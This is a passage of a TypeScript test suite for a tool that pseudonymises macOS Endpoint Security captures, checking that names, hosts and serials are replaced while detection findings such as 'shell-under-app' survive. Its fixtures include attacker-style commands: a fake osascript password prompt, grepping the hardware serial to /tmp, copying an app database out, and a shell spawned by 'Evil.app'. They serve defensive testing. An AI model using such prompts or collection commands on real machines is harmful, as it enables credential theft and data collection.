    const b = runClean(['clean', '-o', '-'], { input: leakInput });
    expect(a.out).not.toBe('');
    expect(b.out).toBe(a.out);
    expect(b.key).toBe(a.key);
  });

  test('a loaded key keeps its placeholders, and new names are numbered after it', () => {
    const dir = tmpDir();
    const key = path.join(dir, 'shared.key.tsv');
    fs.writeFileSync(key, 'kind\tplaceholder\treal\nuser\tuser1\t"jdoe"\nname\tname4.pdf\t"Q3-acquisition.pdf"\n');
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Q3-acquisition.pdf' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Documents/Merger.key' }, 2),
      esCreate(zsh, { path: '/Users/kim/Desktop/x' }, 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-k', key], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(events(r.out).map(e => e.event.create.destination.existing_file.path)).toEqual([
      '/Users/user1/Documents/name4.pdf', '/Users/user1/Documents/name5.key', '/Users/user2/Desktop/name6',
    ]);
    expect(parseKey(r.key).slice(2)).toEqual([
      { kind: 'name', placeholder: 'name5.key', real: 'Merger.key' },
      { kind: 'user', placeholder: 'user2', real: 'kim' },
      { kind: 'name', placeholder: 'name6', real: 'x' },
    ]);
    expect(r.summary['placeholders name']).toBe('2');
    expect(r.summary['placeholders user']).toBe('1');
  });
});

// ---- seeds and account names ------------------------------------------------------------------------------------
describe.skipIf(!fs.existsSync(JQ))('seeds', () => {
  const child = (pid: number): ReturnType<typeof esProc> => esProc({ pid, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh', ppid: 300 });
  const sysImage = (pid: number, p: string): ReturnType<typeof esProc> =>
    esProc({ pid, pidversion: pid + 2000, path: p, platform: true, signingId: `com.apple.${p.split('/').pop()!}`, ppid: 300 });
  const run = (pid: number, p: string, args: string[], cwd: string, seq: number, env: string[] = JDOE_ENV): string =>
    esExec(child(pid), sysImage(pid, p), { args, cwd, env, seq });
  const sameFindings = (raw: string, out: string): void => {
    expect(findingSignature(buildModel(lines(out)))).toEqual(findingSignature(buildModel(lines(raw))));
  };
  /** A seed file of `kind<TAB>value` lines, in a fresh folder. */
  const seedFile = (rows: [string, string][]): string => {
    const f = path.join(tmpDir(), 'seeds.tsv');
    fs.writeFileSync(f, rows.map(([k, v]) => `${k}\t${v}\n`).join(''));
    return f;
  };
  const SEEDS: [string, string][] = [['user', 'jdoe'], ['realname', 'Jane Doe'], ['host', 'Janes-MacBook-Pro'], ['seed', 'C02XK1ABJGH5']];
  // An app (pid N) forks a child (N + 1), which execs a shell: shell-under-app looks at the app.
  const fromApp = (pid: number, app: string, args: string[], seq: number, home = '/Users/code'): string[] => {
    const a = esProc({ pid, path: app, teamId: 'ABCDE12345', signingId: 'com.example.app', ppid: 1 });
    const c = esProc({ pid: pid + 1, path: app, teamId: 'ABCDE12345', signingId: 'com.example.app', ppid: pid });
    return [esFork(a, c, seq), esExec(c, sysImage(pid + 1, '/bin/zsh'), { args, cwd: home, env: [`HOME=${home}`], seq: seq + 1 })];
  };

  test('seeds are replaced anywhere', () => {
    const env = [...JDOE_ENV, 'HOSTNAME=Janes-MacBook-Pro', 'GREETING=hello JANE DOE', 'TERM_TITLE=JANE DOE on Janes-MacBook-Pro'];
    const input = [
      run(800, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Jane Doe, enter your password" default answer "" with hidden answer'], '/', 1),
      run(801, '/usr/sbin/scutil', ['scutil', '--set', 'ComputerName', 'Janes-MacBook-Pro'], '/', 2, env),
      run(802, '/usr/sbin/scutil', ['scutil', '--set', 'LocalHostName', 'janes-macbook-pro'], '/', 3),
      run(803, '/usr/sbin/ioreg', ['ioreg', '-l', '-k', 'C02XK1ABJGH5'], '/', 4),
      run(804, '/bin/sh', ['sh', '-c', 'ioreg -l | grep -i c02xk1abjgh5 > /tmp/serial.txt'], '/', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile(SEEDS)], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(r.out).not.toMatch(/jane|doe|janes|macbook|c02xk1abjgh5/i);
    expect(keyed(r.key, 'user')).toEqual(new Map([['jdoe', 'user1']]));
    expect(keyed(r.key, 'realname')).toEqual(new Map([['Jane Doe', 'Person 1']]));
    expect(keyed(r.key, 'host')).toEqual(new Map([['Janes-MacBook-Pro', 'host1.internal.invalid']]));
    expect(keyed(r.key, 'seed')).toEqual(new Map([['C02XK1ABJGH5', 'seed1']]));
    // Seeds come first in the key, in the seed file's order.
    expect(parseKey(r.key).slice(0, 4).map(k => k.real)).toEqual(SEEDS.map(s => s[1]));
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args[0]![2]).toBe('display dialog "Person 1, enter your password" default answer "" with hidden answer');
    expect(args[1]).toEqual(['scutil', '--set', 'ComputerName', 'host1.internal.invalid']);
    expect(args[2]).toEqual(['scutil', '--set', 'LocalHostName', 'host1.internal.invalid']);
    expect(args[3]).toEqual(['ioreg', '-l', '-k', 'seed1']);
    expect(events(r.out)[1]!.event.exec.env).toEqual(expect.arrayContaining(['HOSTNAME=<redacted>', 'GREETING=<redacted>',
      'TERM_TITLE=Person 1 on host1.internal.invalid']));
    for (const k of ['user', 'realname', 'host', 'seed']) expect(r.summary[`placeholders ${k}`], k).toBe('1');
    sameFindings(input, r.out);
  });

  test('seeds are in the key even when the capture never names them, and a loaded key gives them no second row', () => {
    const dir = tmpDir();
    const key = path.join(dir, 'shared.key.tsv');
    const seeds = seedFile(SEEDS);
    const first = runClean(['clean', '-o', '-', '-k', key, '-S', seeds], { input: '' });
    expect(first.status, first.stderr).toBe(0);
    expect(parseKey(first.key).map(k => k.placeholder)).toEqual(['user1', 'Person 1', 'host1.internal.invalid', 'seed1']);
    const second = runClean(['clean', '-o', '-', '-k', key, '-S', seeds], { input: synthLines().join('\n') + '\n' });
    expect(second.status, second.stderr).toBe(0);
    const rows = parseKey(second.key);
    expect(rows.filter(k => SEEDS.some(s => s[1] === k.real))).toHaveLength(4);
    expect(second.summary['placeholders realname']).toBe('0');
  });

  test('an account name before @ is replaced, however short, and hosts are left for their own step', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/notes.txt' }, 1),
      run(810, '/usr/bin/ssh', ['ssh', 'jdoe@host.example.com'], '/', 2),
      run(811, '/usr/bin/scp', ['scp', '/tmp/a.txt', 'JDoe@host.example.com:/tmp/'], '/', 3),
      run(812, '/bin/sh', ['sh', '-c', 'ssh jdoe@host.example.com uptime; echo jdoe'], '/Users/jdoe/Documents', 4),
      run(813, '/usr/bin/ssh', ['ssh', 'al@host.example.com', 'echo al'], '/', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile([['user', 'al']])], { input });
    expect(r.status, r.stderr).toBe(0);
    const al = keyed(r.key, 'user').get('al');
    const args = events(r.out).filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
    expect(args[0]).toEqual(['ssh', 'user2@host.example.com']);
    expect(args[1]![2]).toBe('user2@host.example.com:/tmp/');
    expect(args[2]![2]).toBe('ssh user2@host.example.com uptime; echo user2');
    // al is shorter than 4 characters: replaced in user@host, kept as a bare word.
    expect(al).toBe('user1');
    expect(args[3]).toEqual(['ssh', 'user1@host.example.com', 'echo al']);
    expect(r.summary['short or common account names']).toBe('al');
    expect(r.out).not.toMatch(/jdoe/i);
    sameFindings(input, r.out);
  });

  test('signing IDs lose account names only', () => {
    const image = (pid: number, signingId: string): ReturnType<typeof esProc> =>
      esProc({ pid, pidversion: pid + 2000, path: `/Users/jdoe/Applications/Tool${pid}`, signingId, teamId: null, ppid: 300 });
    const ids = ['com.jdoe.tool', 'com.JDoe.Tool', 'jdoe-helper', 'com.apple.jdoe-ish', 'com.acme.Merger', 'com.acme.jdoetools'];
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Merger/x.txt' }, 1),
      ...ids.map((id, i) => esExec(child(820 + i), image(820 + i, id), { args: [`Tool${820 + i}`], cwd: '/', env: JDOE_ENV, seq: i + 2 })),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const out = events(r.out).filter(e => e.event.exec).map(e => e.event.exec.target.signing_id as string);
    expect(out).toEqual(['com.user1.tool', 'com.user1.Tool', 'user1-helper', 'com.apple.jdoe-ish', 'com.acme.Merger', 'com.acme.jdoetools']);
    sameFindings(input, r.out);
  });

  test('an account named code does not rewrite Code.app, /dev or options', () => {
    const vsc = '/Applications/Visual Studio Code.app/Contents/MacOS/Electron';
    const helper = '/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper.app/Contents/MacOS/Code Helper';
    const codeApp = '/Applications/Code.app/Contents/MacOS/Code';
    const evil = '/Applications/Evil.app/Contents/MacOS/Evil';
    // An app (pid N) forks a child (N + 1), which execs a shell: shell-under-app looks at the app.
    const fromApp = (pid: number, app: string, args: string[], seq: number): string[] => {
      const a = esProc({ pid, path: app, teamId: 'ABCDE12345', signingId: 'com.example.app', ppid: 1 });
      const c = esProc({ pid: pid + 1, path: app, teamId: 'ABCDE12345', signingId: 'com.example.app', ppid: pid });
      return [esFork(a, c, seq), esExec(c, sysImage(pid + 1, '/bin/zsh'), { args, cwd: '/Users/code', env: ['HOME=/Users/code', 'USER=code'], seq: seq + 1 })];
    };
    const input = [
      esCreate(zsh, { path: '/Users/code/Documents/plan.txt' }, 1),
      ...fromApp(900, vsc, ['/bin/zsh', '-c', 'code --version > /dev/null'], 2),
      ...fromApp(902, helper, ['/bin/zsh', '-c', 'ps aux | grep "Code Helper"'], 4),
      ...fromApp(904, codeApp, ['/bin/zsh', '-c', 'open -a "Visual Studio Code.app" --args --code --no-code'], 6),
      ...fromApp(906, evil, ['/bin/zsh', '-c', 'echo dev; cat /dev/null'], 8),
      run(910, '/usr/bin/ssh', ['ssh', 'dev@host.example.com', 'ls', '/dev/null'], '/', 10),
      // A bundle named by a bundle ID has its parts replaced like any bundle ID.
      esCreate(zsh, { path: '/Applications/Foo.app/Contents/XPCServices/com.code.Foo.Helper.xpc/Contents/MacOS/x' }, 11),
      esCreate(zsh, { path: '/Users/code/Library/PlugIns/com.code.Tool.appex/y' }, 12),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile([['user', 'code'], ['user', 'dev']])], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toMatch(/^\/Users\/user1\/Documents\/name\d+\.txt$/);
    const execs = ev.filter(e => e.event.exec);
    expect(execs.map(e => e.process.executable.path)).toEqual([vsc, helper, codeApp, evil, '/bin/zsh']);
    expect(execs.map(e => e.event.exec.args[2])).toEqual([
      // A bare word that is an account name is replaced, as any account name of 4 characters or more is.
      'user1 --version > /dev/null', 'ps aux | grep "Code Helper"', 'open -a "Visual Studio Code.app" --args --code --no-code',
      'echo dev; cat /dev/null', 'ls',
    ]);
    expect(execs[4]!.event.exec.args).toEqual(['ssh', 'user2@host.example.com', 'ls', '/dev/null']);
    expect(execs[0]!.event.exec.env).toEqual(['HOME=/Users/user1', 'USER=<redacted>']);
    const created = ev.filter(e => e.event.create).map(e => e.event.create.destination.existing_file.path as string);
    expect(created[1]).toBe('/Applications/Foo.app/Contents/XPCServices/com.user1.Foo.Helper.xpc/Contents/MacOS/x');
    expect(created[2]).toMatch(/^\/Users\/user1\/Library\/PlugIns\/com\.user1\.Tool\.appex\/name\d+$/);
    const raw = findingSignature(buildModel(lines(input)));
    // Only Evil.app's shell is a finding: Code.app and Visual Studio Code.app are editors that run shells.
    const sua = [...raw.entries()].filter(([, v]) => v.some(f => f.startsWith('shell-under-app:'))).map(([k]) => k);
    expect(sua).toEqual(['907:1907']);
    sameFindings(input, r.out);
    expect(r.summary['short or common account names']).toBe('code, dev');
  });

  test('an account named like a rule word is replaced in paths but stays as a bare word, and is listed', () => {
    const input = [
      esCreate(zsh, { path: '/Users/test/Documents/plan.txt' }, 1),
      run(920, '/bin/sh', ['sh', '-c', 'npm test && ssh test@host.example.com'], '/', 2, ['HOME=/Users/test']),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toMatch(/^\/Users\/user1\/Documents\/name\d+\.txt$/);
    expect(ev[1]!.event.exec.args[2]).toBe('npm test && ssh user1@host.example.com');
    expect(ev[1]!.event.exec.env).toEqual(['HOME=/Users/user1']);
    expect(r.summary['short or common account names']).toBe('test');
  });

  test('account names and seeds are whole words of letters and digits; references and options keep them, environment names do not', () => {
    const env = ['HOME=/Users/home', 'USER=home', 'HOME_DIR=/tmp', 'NOTE=jdoe_backup'];
    const input = [
      run(940, '/bin/echo', ['echo', 'JOSÉ NÚÑEZ', '$HOME', '${HOME}/x', 'home', 'HOME', 'homework', 'jdoe_backup', 'JDoe-laptop', 'JDOE2', '--home=/tmp', 'x=jdoe'], '/', 1, env),
      run(941, '/bin/sh', ['sh', '-c', 'cp ~/Library/Application\\ Support/Jane\\ Doe\\ Sync/a.db /tmp/ && echo JANE\\ DOE'], '/', 2, env),
      run(942, '/bin/ls', ['ls', '/Library/Application Support/Jane Doe Sync'], '/', 3, env),
      // Relative arguments and a new file's bare name: kept vendor folders still lose seeds.
      run(943, '/bin/ls', ['ls', 'Library/Application Support/Jane Doe Sync/x.db', 'Library/Application Support/jdoe_cache/y'], '/Users/jdoe', 4, env),
      esCreate(zsh, { dir: '/Users/jdoe/Library/Application Support', filename: 'Jane Doe Sync' }, 5),
      esCreate(zsh, { dir: '/Users/jdoe/Library/Application Support', filename: 'jdoe_cache' }, 6),
    ].join('\n') + '\n';
    const seeds = seedFile([['user', 'home'], ['user', 'jdoe'], ['realname', 'José Núñez'], ['realname', 'Jane Doe']]);
    const r = runClean(['clean', '-o', '-', '-S', seeds], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.exec.args).toEqual(['echo', 'Person 1', '$HOME', `\${HOME}/${keyed(r.key, 'name').get('x')}`, 'user1', 'user1', 'homework', 'user2_backup', 'user2-laptop', 'JDOE2', '--home=/tmp', 'x=user2']);
    // Only HOME's value is still cleaned; the others are redacted. Environment names keep their standard names (HOME, USER),
    // but lose account names in other names (Task 6 review ruling I7): HOME_DIR is user1_DIR.
    expect(ev[0]!.event.exec.env).toEqual(['HOME=/Users/user1', 'USER=<redacted>', 'user1_DIR=<redacted>', 'NOTE=<redacted>']);
    // A seed written with escaped spaces in shell code is replaced, and its placeholder keeps the escapes.
    expect(ev[1]!.event.exec.args[2]).toBe(`cp ~/Library/Application\\ Support/Person\\ 2\\ Sync/${keyed(r.key, 'name').get('a.db')} /tmp/ && echo Person\\ 2`);
    expect(ev[2]!.event.exec.args[1]).toBe('/Library/Application Support/Person 2 Sync');
    const n = keyed(r.key, 'name');
    expect(ev[3]!.event.exec.args).toEqual(['ls', `Library/Application Support/Person 2 Sync/${n.get('x.db')}`, `Library/Application Support/user2_cache/${n.get('y')}`]);
    expect(ev[4]!.event.create.destination.new_path.filename).toBe('Person 2 Sync');
    expect(ev[5]!.event.create.destination.new_path.filename).toBe('user2_cache');
    // JDOE2 is another word.
    expect(r.out.replace('"JDOE2"', '')).not.toMatch(/jdoe|josé|núñez|jane|doe/i);
  });

  // Every string is tested against a regex of all the seeds: a seed with regex characters must not break it.
  test('seeds with regex characters are matched literally, and no event is lost', () => {
    const input = [
      run(950, '/bin/echo', ['echo', "Jane's MacBook Pro (2)", 'janes-mbp.corp.example', 'janes-mbpXcorpYexample', 'ab+c[1]', 'abbc1', 'x.y*z'], '/', 1),
      run(951, '/bin/sh', ['sh', '-c', "echo JANE'S MACBOOK PRO (2) && ping -c1 Janes-MBP.corp.example"], '/', 2),
    ].join('\n') + '\n';
    const seeds = seedFile([['host', "Jane's MacBook Pro (2)"], ['host', 'janes-mbp.corp.example'], ['seed', 'ab+c[1]'], ['seed', 'x.y*z']]);
    const r = runClean(['clean', '-o', '-', '-S', seeds], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(r.summary['events out']).toBe('2');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args[0]).toEqual(['echo', 'host1.internal.invalid', 'host2.internal.invalid', 'janes-mbpXcorpYexample', 'seed1', 'abbc1', 'seed2']);
    expect(args[1]![2]).toBe("echo host1.internal.invalid && ping -c1 host2.internal.invalid");
  });

  // The rules read app and helper names whole (shell-under-app: Code Helper, Visual Studio Code.app).
  test('a bundle or program name of several words keeps account names and seeds whole, and findings stay', () => {
    const plugin = '/Applications/VSCode.app/Contents/Frameworks/Code Helper (Plugin).app/Contents/MacOS/Code Helper (Plugin)';
    const vsc = '/Applications/Visual Studio Code.app/Contents/MacOS/Electron';
    const helper2 = '/Applications/Visual Studio Code 2.app/Contents/Frameworks/Code Helper.app/Contents/MacOS/Code Helper';
    const input = [
      ...fromApp(960, plugin, ['/bin/zsh', '-c', 'echo hi'], 1),
      ...fromApp(962, vsc, ['/bin/zsh', '-c', 'open -a "Code Tools.app" && open -a "Visual Studio Code.app"'], 3),
      ...fromApp(964, helper2, ['/bin/zsh', '-c', 'echo hi'], 5),
      esCreate(zsh, { path: '/Applications/Code Tools.app/Contents/MacOS/Tool' }, 7),
      run(966, '/usr/bin/open', ['open', '-a', 'Code Tools.app'], '/', 8),
    ].join('\n') + '\n';
    for (const seeds of [[['user', 'code']], [['user', 'studio']], [['user', 'visual'], ['user', 'helper']]] as [string, string][][]) {
      for (const stdin of [false, true]) {
        const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-', '-S', seedFile(seeds)] : ['clean', '-o', '-', '-S', seedFile(seeds)], { input });
        expect(r.status, r.stderr).toBe(0);
        const ev = events(r.out);
        const what = `${seeds.map(s => s[1]).join('+')} stdin=${stdin}`;
        // Bundles named like the apps shell-under-app lists (Visual Studio Code.app) and program names stay whole; in
        // another bundle name only a weak account word (code) stays.
        const helper2Out = seeds[0]![1] === 'code' ? helper2
          : seeds[0]![1] === 'studio' ? helper2.replace('Visual Studio Code 2.app', 'Visual user1 Code 2.app')
          : helper2.replace('Visual Studio Code 2.app', 'user1 Studio Code 2.app').replace('Code Helper.app', 'Code user2.app');
        const pluginOut = seeds[0]![1] === 'visual' ? plugin.replace('Code Helper (Plugin).app', 'Code user2 (Plugin).app') : plugin;
        expect(ev.filter(e => e.event.fork).map(e => e.process.executable.path), what).toEqual([pluginOut, vsc, helper2Out]);
        // In text, only a weak word (short, common or a rule word: code) is kept inside a bundle name; studio, visual
        // and helper are replaced there like anywhere in text.
        const quoted = seeds[0]![1] === 'code' ? 'open -a "Code Tools.app" && open -a "Visual Studio Code.app"'
          : seeds[0]![1] === 'studio' ? 'open -a "Code Tools.app" && open -a "Visual user1 Code.app"'
          : 'open -a "Code Tools.app" && open -a "user1 Studio Code.app"';
        expect(ev.filter(e => e.event.exec).map(e => e.event.exec.args), what).toEqual([
          ['/bin/zsh', '-c', 'echo hi'], ['/bin/zsh', '-c', quoted],
          ['/bin/zsh', '-c', 'echo hi'], ['open', '-a', 'Code Tools.app'],
        ]);
        expect(ev.find(e => e.event.create)!.event.create.destination.existing_file.path, what).toBe('/Applications/Code Tools.app/Contents/MacOS/Tool');
        sameFindings(input, r.out);
      }
    }
  });

  // A bundle suffix at the end of a sentence does not make the sentence a bundle name.
  test('a host name or full name in text that ends in a bundle name is replaced', () => {
    const input = [
      run(990, '/bin/sh', ['sh', '-c', 'echo "Janes-MacBook-Pro has Zoom.app"'], '/', 1),
      run(991, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Janes-MacBook-Pro has Zoom.app" with hidden answer'], '/', 2),
      run(992, '/bin/echo', ['echo', 'Jane Doe uses Zoom.app', 'jdoe has Zoom.app'], '/', 3),
      esCreate(zsh, { path: '/Applications/Janes-MacBook-Pro Tools.app/Contents/MacOS/x' }, 4),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile(SEEDS)], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.exec.args[2]).toBe('echo "host1.internal.invalid has Zoom.app"');
    expect(ev[1]!.event.exec.args[2]).toBe('display dialog "host1.internal.invalid has Zoom.app" with hidden answer');
    expect(ev[2]!.event.exec.args).toEqual(['echo', 'Person 1 uses Zoom.app', 'user1 has Zoom.app']);
    expect(r.out).not.toMatch(/Janes|MacBook|Jane Doe|jdoe/i);
    sameFindings(input, r.out);
  });

  // Only an account name is kept inside a bundle name, and only where it is a weak word or a path component (the rules
  // read app names: Code.app). A host name, full name or other seed is replaced there like anywhere.
  test('host names, full names and seeds inside bundle names are replaced, in text and in paths', () => {
    const helper = '/Applications/Jane Doe.app/Contents/MacOS/Helper';
    const input = [
      run(1000, '/bin/echo', ['echo', 'Jane Doe.app', 'Janes-MacBook-Pro.app', 'C02XK1ABJGH5.app', 'jdoe.app'], '/', 1),
      run(1001, '/usr/bin/open', ['open', '-a', 'Jane Doe.app'], '/', 2),
      run(1002, '/bin/sh', ['sh', '-c', 'open -a "Jane Doe.app" && open -a Janes-MacBook-Pro.app'], '/', 3),
      esCreate(zsh, { path: '/Applications/Jane Doe.app/Contents/MacOS/x' }, 4),
      esCreate(zsh, { path: '/Applications/Janes-MacBook-Pro.app/Contents/Info.plist' }, 5),
      esCreate(zsh, { path: '/Applications/Janes-MacBook-Pro Tools.app/Contents/Info.plist' }, 6),
      esCreate(zsh, { path: '/Applications/jdoe.app/Contents/Info.plist' }, 7),
      esCreate(zsh, { path: '/Applications/jdoe-tools.app/Contents/Info.plist' }, 10),
      esCreate(zsh, { path: '/Applications/Jdoe Sync.app/Contents/Info.plist' }, 11),
      ...fromApp(1003, helper, ['/bin/zsh', '-c', 'echo hi'], 8),
    ].join('\n') + '\n';
    for (const stdin of [false, true]) {
      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-', '-S', seedFile(SEEDS)] : ['clean', '-o', '-', '-S', seedFile(SEEDS)], { input });
      expect(r.status, r.stderr).toBe(0);
      const ev = events(r.out);
      const args = ev.filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
      expect(args[0]).toEqual(['echo', 'Person 1.app', 'host1.internal.invalid.app', 'seed1.app', 'user1.app']);
      expect(args[1]).toEqual(['open', '-a', 'Person 1.app']);
      expect(args[2]![2]).toBe('open -a "Person 1.app" && open -a host1.internal.invalid.app');
      expect(ev.filter(e => e.event.create).map(e => e.event.create.destination.existing_file.path)).toEqual([
        '/Applications/Person 1.app/Contents/MacOS/x', '/Applications/host1.internal.invalid.app/Contents/Info.plist',
        '/Applications/host1.internal.invalid Tools.app/Contents/Info.plist',
        // Only a weak account word (short, common or a rule word: code) stays in a bundle name; jdoe does not.
        '/Applications/user1.app/Contents/Info.plist', '/Applications/user1-tools.app/Contents/Info.plist',
        '/Applications/user1 Sync.app/Contents/Info.plist',
      ]);
      expect(ev.find(e => e.event.fork)!.process.executable.path).toBe('/Applications/Person 1.app/Contents/MacOS/Helper');
      expect(r.out).not.toMatch(/Jane|Doe|Janes|MacBook|C02XK1ABJGH5|jdoe/i);
      sameFindings(input, r.out);
    }
  });

  // Controller ruling I4: a full-name, host or other seed is replaced even in a program's name, with the placeholder it
  // has everywhere, so the exec path and every other mention stay linked. An account name in a program name stays.
  test('full-name and host seeds are replaced in program names too; account names in them stay', () => {
    const app = '/Applications/Jane Doe.app/Contents/MacOS/Jane Doe';
    const host = '/Applications/Janes-MacBook-Pro.app/Contents/MacOS/Janes-MacBook-Pro';
    const input = [
      ...fromApp(1020, app, ['/bin/zsh', '-c', 'echo Jane Doe'], 1),
      esExec(child(1022), esProc({ pid: 1022, pidversion: 3022, path: host, signingId: 'com.example.sync', ppid: 300 }),
        { args: [host, '--sync', 'Janes-MacBook-Pro'], cwd: '/', env: JDOE_ENV, seq: 3 }),
      esExec(child(1023), esProc({ pid: 1023, path: '/Users/Shared/jdoe-agent', signingId: null, ppid: 300 }),
        { args: ['jdoe-agent', '--user', 'jdoe-agent'], cwd: '/', env: JDOE_ENV, seq: 4 }),
      run(1024, '/bin/echo', ['echo', 'Jane Doe', 'Janes-MacBook-Pro'], '/', 5),
    ].join('\n') + '\n';
    for (const stdin of [false, true]) {
      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-', '-S', seedFile(SEEDS)] : ['clean', '-o', '-', '-S', seedFile(SEEDS)], { input });
      expect(r.status, r.stderr).toBe(0);
      const ev = events(r.out);
      expect(ev.find(e => e.event.fork)!.process.executable.path).toBe('/Applications/Person 1.app/Contents/MacOS/Person 1');
      const execs = ev.filter(e => e.event.exec);
      expect(execs[0]!.event.exec.args).toEqual(['/bin/zsh', '-c', 'echo Person 1']);
      const hostOut = '/Applications/host1.internal.invalid.app/Contents/MacOS/host1.internal.invalid';
      expect(execs[1]!.event.exec.target.executable.path).toBe(hostOut);
      expect(execs[1]!.event.exec.args).toEqual([hostOut, '--sync', 'host1.internal.invalid']);
      expect(execs[2]!.event.exec.target.executable.path).toBe('/Users/Shared/jdoe-agent');
      expect(execs[2]!.event.exec.args).toEqual(['jdoe-agent', '--user', 'jdoe-agent']);
      expect(execs[3]!.event.exec.args).toEqual(['echo', 'Person 1', 'host1.internal.invalid']);
      expect(r.out).not.toMatch(/Jane|Janes|MacBook/i);
      sameFindings(input, r.out);
    }
  });

  // shell-under-app skips shells under the apps it lists (Code.app, Claude.app …): a seed that is one of those names
  // stays in a bundle name of exactly that name, so the finding does not appear.
  test('a seed that is the name of an app shell-under-app lists stays in that bundle name', () => {
    const input = [
      ...fromApp(1010, '/Applications/Claude.app/Contents/MacOS/Electron', ['/bin/zsh', '-c', 'echo hi'], 1),
      ...fromApp(1012, '/Applications/Cursor.app/Contents/MacOS/Electron', ['/bin/zsh', '-c', 'echo hi'], 3),
      ...fromApp(1014, '/Applications/Claude Tools.app/Contents/MacOS/Tool', ['/bin/zsh', '-c', 'echo hi'], 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile([['host', 'Claude'], ['realname', 'Cursor']])], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(events(r.out).filter(e => e.event.fork).map(e => e.process.executable.path)).toEqual([
      '/Applications/Claude.app/Contents/MacOS/Electron', '/Applications/Cursor.app/Contents/MacOS/Electron',
      '/Applications/host1.internal.invalid Tools.app/Contents/MacOS/Tool',
    ]);
    sameFindings(input, r.out);
  });

  // A key made from seeds on one run is the only source of them on the next (-k without -S).
  test.skipIf(process.platform !== 'darwin')('a loaded key matches its names composed or decomposed', () => {
    const nfc = 'José Núñez';
    const key = path.join(tmpDir(), 'shared.key.tsv');
    expect(runClean(['clean', '-o', '-', '-k', key, '-S', seedFile([['realname', nfc], ['host', 'Café-Mac']])], { input: '' }).status).toBe(0);
    const input = run(995, '/bin/echo', ['echo', nfc.normalize('NFD'), 'CAFÉ-MAC'.normalize('NFD'), nfc], '/', 1) + '\n';
    const r = runClean(['clean', '-o', '-', '-k', key], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(events(r.out)[0]!.event.exec.args).toEqual(['echo', 'Person 1', 'host1.internal.invalid', 'Person 1']);
  });

  // dscl gives full names composed (NFC); file systems and some apps write them decomposed (NFD).
  test.skipIf(process.platform !== 'darwin')('a seed is matched composed or decomposed', () => {
    const nfc = 'José Núñez';
    const nfd = nfc.normalize('NFD');
    expect(nfd).not.toBe(nfc);
    const input = [
      run(970, '/usr/bin/osascript', ['osascript', '-e', `display dialog "${nfd}, enter your password" with hidden answer`], '/', 1),
      run(971, '/bin/echo', ['echo', nfd, nfc, nfd.toUpperCase()], '/', 2),
    ].join('\n') + '\n';
    for (const seed of [nfc, nfd]) {
      const r = runClean(['clean', '-o', '-', '-S', seedFile([['realname', seed]])], { input });
      expect(r.status, r.stderr).toBe(0);
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      expect(args[0]![2]).toBe('display dialog "Person 1, enter your password" with hidden answer');
      expect(args[1]).toEqual(['echo', 'Person 1', 'Person 1', 'Person 1']);
      expect(parseKey(r.key).filter(k => k.kind === 'realname')).toEqual([{ kind: 'realname', placeholder: 'Person 1', real: seed }]);
    }
  });

  test('a signing ID loses a seed with dashes, or one that is the whole ID', () => {
    const image = (pid: number, signingId: string): ReturnType<typeof esProc> =>
      esProc({ pid, pidversion: pid + 2000, path: `/opt/tools/Tool${pid}`, signingId, teamId: null, ppid: 300 });
    const uuid = '564D1234-ABCD-4EF0-9876-0123456789AB';
    const ids = ['com.Janes-MacBook-Pro.tool', uuid, uuid.toLowerCase(), 'com.jdoe-tools.x', 'com.apple.Janes-MacBook-Pro', 'Janes-MacBook-Pro-helper', 'com.xjanes-macbook-pro.y'];
    const input = ids.map((id, i) => esExec(child(975 + i), image(975 + i, id), { args: [`Tool${975 + i}`], cwd: '/', env: [], seq: i + 1 })).join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile([['user', 'jdoe'], ['host', 'Janes-MacBook-Pro'], ['seed', uuid]])], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(events(r.out).map(e => e.event.exec.target.signing_id)).toEqual([
      'com.host1.internal.invalid.tool', 'seed1', 'seed1', 'com.user1-tools.x', 'com.apple.Janes-MacBook-Pro',
      'host1.internal.invalid-helper', 'com.xjanes-macbook-pro.y',
    ]);
  });

  test('seed values are trimmed, so a stray space does not keep them from matching', () => {
    const input = run(980, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Jane Doe" with hidden answer', 'jdoe@host.example.com'], '/', 1) + '\n';
